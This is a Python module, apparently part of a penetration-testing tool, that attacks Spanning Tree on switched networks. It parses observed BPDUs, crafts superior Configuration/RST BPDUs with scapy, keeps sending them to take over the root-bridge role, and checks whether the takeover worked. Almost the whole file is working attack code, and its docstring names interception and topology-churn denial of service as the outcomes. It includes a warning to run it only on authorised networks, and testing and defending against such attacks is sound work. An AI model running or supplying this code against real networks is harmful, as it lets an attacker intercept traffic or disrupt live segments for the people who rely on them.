"""STP / RSTP spanning-tree attacks.

Spanning Tree (802.1D) elects a single *root bridge* for a switched topology by
comparing Bridge IDs -- an 8-byte value of a 2-byte priority followed by the
bridge's 6-byte MAC. The numerically lowest Bridge ID wins; every switch then
forwards toward that root, which shapes the entire L2 forwarding topology.

The attack is a direct consequence: a bridge accepts a *superior* Configuration
/ RST BPDU (one advertising a lower Bridge ID as root) from any port it runs STP
on, with no authentication. An attacker who emits a BPDU claiming a Bridge ID
lower than the current root becomes the root bridge, pulling traffic paths
toward itself (and, on a two-port foothold, onto an interception path). Even
without interception it is a potent topology-churn DoS.

BPDUs are LLC frames (not EtherType): IEEE 802.3 length framing + an 802.2 LLC
header (DSAP/SSAP 0x42, UI control) to the bridge group MAC 01:80:c2:00:00:00.

This module both *parses* observed BPDUs (to learn the current root and decide
whether we would win) and *crafts* superior BPDUs to claim the root role. It
leans on scapy's STP/LLC/Dot3 layers for the wire format and keeps the election
logic -- Bridge ID comparison, win prediction -- as plain, unit-testable
functions.

WARNING: taking over the root bridge reshapes a live L2 segment and can black-
hole or loop traffic. Only run --stp-takeover against networks you are
authorised to disrupt, and keep out-of-band access -- see the HSRP/GLBP footgun.
"""

from scapy.all import Dot3, LLC, STP, AsyncSniffer, sendp

import time as _time


# Bridge group address that 802.1D bridges process for STP.
STP_MULTICAST_MAC = '01:80:c2:00:00:00'

# 802.2 LLC header identifying a BPDU: Spanning Tree SAPs + UI control.
LLC_DSAP = 0x42
LLC_SSAP = 0x42
LLC_CTRL = 0x03

# STP protocol version / BPDU type numbers.
STP_VERSION = 0x00
RSTP_VERSION = 0x02
BPDU_TYPE_CONFIG = 0x00   # 802.1D Configuration BPDU
BPDU_TYPE_RST = 0x02      # 802.1w/RSTP (and MSTP) BPDU
BPDU_TYPE_TCN = 0x80      # Topology Change Notification

# RST BPDU flag bits (802.1w). A plausible "I am the designated, forwarding root
# port" flag set so RSTP peers accept us promptly: Proposal(0x02) off, port role
# = Designated(0b11 -> 0x0C), Learning(0x10), Forwarding(0x20).
RST_FLAGS_DESIGNATED_FWD = 0x3C

# Default bridge priority (802.1D). Real switches ship 32768.
DEFAULT_PRIORITY = 32768


def bridge_key(priority, mac):
    """Return a comparable (priority, mac_bytes) tuple for a Bridge ID.

    STP picks the numerically *lowest* Bridge ID as root: priority first, then
    MAC as a tiebreak. Representing the MAC as its 6 raw bytes makes tuple
    comparison match the on-wire byte comparison exactly.
    """
    mac_bytes = bytes(int(o, 16) for o in str(mac).split(':'))
    return (int(priority), mac_bytes)


def is_superior(priority_a, mac_a, priority_b, mac_b):
    """True if Bridge ID A would beat Bridge ID B in a root election (A < B)."""
    return bridge_key(priority_a, mac_a) < bridge_key(priority_b, mac_b)


def format_bridge_id(priority, mac):
    return '{}/{}'.format(priority, mac)


def build_bpdu(src_mac, root_priority, root_mac, bridge_priority=None,
               bridge_mac=None, path_cost=0, version=STP_VERSION,
               bpdu_type=BPDU_TYPE_CONFIG, flags=0,
               port_id=0x8001):
    """Craft a Configuration/RST BPDU.

    Defaults advertise the *same* bridge as both root and transmitter with zero
    path cost -- i.e. "I am the root" -- which is exactly the superior-root claim
    the takeover needs. ``bridge_*`` default to the root values.

    The default is a classic 802.1D Configuration BPDU (version 0, type 0): it
    is processed by Linux kernel bridges and by RSTP switches alike (RSTP falls
    back to STP compatibility on a port that hears legacy BPDUs, and a superior
    root still wins the election). Pass version=RSTP_VERSION / bpdu_type=
    BPDU_TYPE_RST (with RST flags) to emit an RSTP BPDU instead.
    """
    if bridge_priority is None:
        bridge_priority = root_priority
    if bridge_mac is None:
        bridge_mac = root_mac
    stp = STP(
        proto=0,
        version=version,
        bpdutype=bpdu_type,
        bpduflags=flags,
        rootid=root_priority,
        rootmac=root_mac,
        pathcost=path_cost,
        bridgeid=bridge_priority,
        bridgemac=bridge_mac,
        portid=port_id,
        age=0,
        maxage=20,
        hellotime=2,
        fwddelay=15,
    )
    return (Dot3(dst=STP_MULTICAST_MAC, src=src_mac) /
            LLC(dsap=LLC_DSAP, ssap=LLC_SSAP, ctrl=LLC_CTRL) /
            stp)


def parse_bpdu(packet):
    """Extract STP fields from a sniffed frame, or None if it isn't a BPDU.

    Returns the advertised root Bridge ID, the transmitting bridge's ID, the
    root path cost, version/type, and the sender's MAC.
    """
    if not packet.haslayer(STP):
        return None
    stp = packet[STP]
    src = packet[Dot3].src if packet.haslayer(Dot3) else (
        packet.src if hasattr(packet, 'src') else None)
    return {
        'version': stp.version,
        'bpdu_type': stp.bpdutype,
        'flags': stp.bpduflags,
        'root_priority': stp.rootid,
        'root_mac': stp.rootmac,
        'path_cost': stp.pathcost,
        'bridge_priority': stp.bridgeid,
        'bridge_mac': stp.bridgemac,
        'port_id': stp.portid,
        'src_mac': src,
    }


def observe(iface, timeout=10.0):
    """Sniff BPDUs on ``iface`` and summarise the current spanning tree.

    Returns a dict with the most superior root seen (``root_priority`` /
    ``root_mac``), every distinct transmitting bridge, and the raw BPDU count.
    ``root`` is None when no BPDU was heard (port may have STP disabled, be an
    edge/portfast port, or filter BPDUs).
    """
    bpf = 'ether dst {}'.format(STP_MULTICAST_MAC)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(timeout)
    captured = sniffer.stop() or []

    bridges = {}
    root = None
    count = 0
    for pkt in captured:
        info = parse_bpdu(pkt)
        if not info:
            continue
        count += 1
        bridges[(info['bridge_priority'], info['bridge_mac'])] = info
        cand = (info['root_priority'], info['root_mac'])
        if root is None or is_superior(cand[0], cand[1], root[0], root[1]):
            root = cand
    return {
        'root_priority': root[0] if root else None,
        'root_mac': root[1] if root else None,
        'bridges': list(bridges.values()),
        'bpdu_count': count,
    }


def claim_root(iface, src_mac, priority, duration, hello=2.0,
               rstp=False, progress=None):
    """Repeatedly emit a superior BPDU claiming the root role for ``duration``s.

    STP only keeps us root while we keep advertising (every ``hello`` seconds),
    so we re-send until ``duration`` elapses. Returns the number of BPDUs sent.
    Defaults to a classic 802.1D Configuration BPDU (widest compatibility); set
    ``rstp=True`` to emit an RSTP BPDU.
    """
    if rstp:
        bpdu = build_bpdu(src_mac, priority, src_mac, version=RSTP_VERSION,
                          bpdu_type=BPDU_TYPE_RST, flags=RST_FLAGS_DESIGNATED_FWD)
    else:
        bpdu = build_bpdu(src_mac, priority, src_mac)
    sent = 0
    deadline = _time.time() + duration
    while _time.time() < deadline:
        sendp(bpdu, iface=iface, verbose=0)
        sent += 1
        if progress:
            progress(sent)
        _time.sleep(hello)
    return sent


def verify_takeover(iface, our_priority, our_mac, timeout=8.0):
    """After claiming, judge whether the segment now treats us as root.

    Passive verification from the attacker's port has an inherent limit: once we
    become root, the victim makes our port its *root port* and stops sending
    BPDUs toward us -- so a successful takeover often yields silence, not a BPDU
    citing us. We therefore report one of three states in ``status``:

    * ``confirmed`` -- a BPDU was heard citing our Bridge ID as root.
    * ``likely``    -- no competing BPDU remains; consistent with success (the
      victim went quiet on our root port). Confirm out of band via the switch's
      root bridge id. (A port that went *down* instead may be BPDU-guard.)
    * ``blocked``   -- a BPDU still cites a different (superior or old) root;
      root-guard may be ignoring us, or a more-superior bridge exists.

    ``success`` is True only for ``confirmed``.
    """
    obs = observe(iface, timeout=timeout)
    our_key = bridge_key(our_priority, our_mac)
    result = {
        'success': False,
        'status': None,
        'observed_root': None,
        'bpdu_count': obs['bpdu_count'],
        'note': None,
    }
    if obs['root_priority'] is None:
        result['status'] = 'likely'
        result['note'] = ('No competing BPDUs remain. A successful takeover '
                          'silences the victim on our (now root) port, so this is '
                          'consistent with success -- confirm via the switch root '
                          'bridge id. If the port instead went down, BPDU-guard '
                          'may have err-disabled it.')
        return result
    result['observed_root'] = (obs['root_priority'], obs['root_mac'])
    if bridge_key(obs['root_priority'], obs['root_mac']) == our_key:
        result['success'] = True
        result['status'] = 'confirmed'
    else:
        result['status'] = 'blocked'
        result['note'] = ('Segment still cites {} as root -- root-guard may be '
                          'ignoring our BPDU, or a more-superior bridge exists.'
                          .format(format_bridge_id(obs['root_priority'], obs['root_mac'])))
    return result
